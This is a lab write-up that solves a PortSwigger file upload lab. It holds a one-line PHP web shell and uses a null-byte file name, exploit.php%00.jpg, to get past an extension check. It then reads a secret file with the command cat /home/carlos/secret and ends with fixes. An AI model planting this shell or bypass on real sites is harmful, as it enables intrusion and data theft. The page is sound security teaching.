# A web shell named .jpg

`lab` · `file upload` · `2026-03` · `portswigger web security academy`

![A framed landscape photo with one corner peeled back, and PHP code under it](web-shell-named-jpg.px.png)

A site lets users upload a profile photo and accepts only JPG and PNG names. One hidden character in the file name makes the check see a photo and the disk store a program.

I did the lab. AI only wrote this page.

## The problem in one picture

```text
 the name I send:   exploit.php%00.jpg

 the check reads the end          the save step stops at %00
 ┌──────────────────────┐         ┌──────────────────────┐
 │ exploit.php%00[.jpg] │         │ [exploit.php]%00.jpg │
 └──────────┬───────────┘         └──────────┬───────────┘
            ▼                                ▼
     "a photo, allow it"              avatars/exploit.php
```

Two parts of one program read the same name and disagree about where it ends.

## Step 1: Make a small shell

The file is one line of PHP. It runs the text in the `cmd` parameter as a system command:

```php
<?php system($_GET['cmd']); ?>
```

## Step 2: Find what the check looks at

I uploaded the same file three times and changed only its name, the last two times in Burp Repeater:

| File name | Answer |
|---|---|
| `exploit.php` | 403, only JPG and PNG |
| `exploit.php.jpg` | 200, saved with that name |
| `exploit.php%00.jpg` | 200, saved as `exploit.php` |

The second try shows that the filter reads only the end of the name. It passes, but it is not useful. The server sends the file as an image, and the browser says the image contains errors. The code is there and never runs.

Both accepted requests still said `Content-Type: application/x-php`. So the filter does not look at the type, and it does not look at the content.

## Step 3: Hide the end of the name

`%00` is a null byte. In C, a null byte marks the end of a text. If a filter written in a higher language passes the name to older code below it, that code stops reading there.

The answer to the third upload shows it: the server says that `avatars/exploit.php` was uploaded. The `.jpg` is gone.

## Step 4: Run commands

Now the address of my "photo" is a program:

```text
 /files/avatars/exploit.php?cmd=cat /home/carlos/secret
                                │
                                └──▶ prints the secret
```

The secret goes into the lab's answer box, and the lab is solved.

## Why it worked

There are three separate mistakes, and each one alone would have stopped me if it were fixed:

- The name is checked in one form and used in another.
- The user chooses the name on disk.
- The upload folder is allowed to run PHP.

## How to fix it

- Give each upload a new random name, and add the extension on the server.
- Decode the name first, then compare it with a short list of allowed extensions. Refuse names with control characters.
- Open the file as an image and save it again. Code does not survive that easily.
- Store uploads where the web server never runs scripts. This one matters most, because it still helps when the others fail.

The lab: [Web shell upload via obfuscated file extension](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension), a training target made for this.
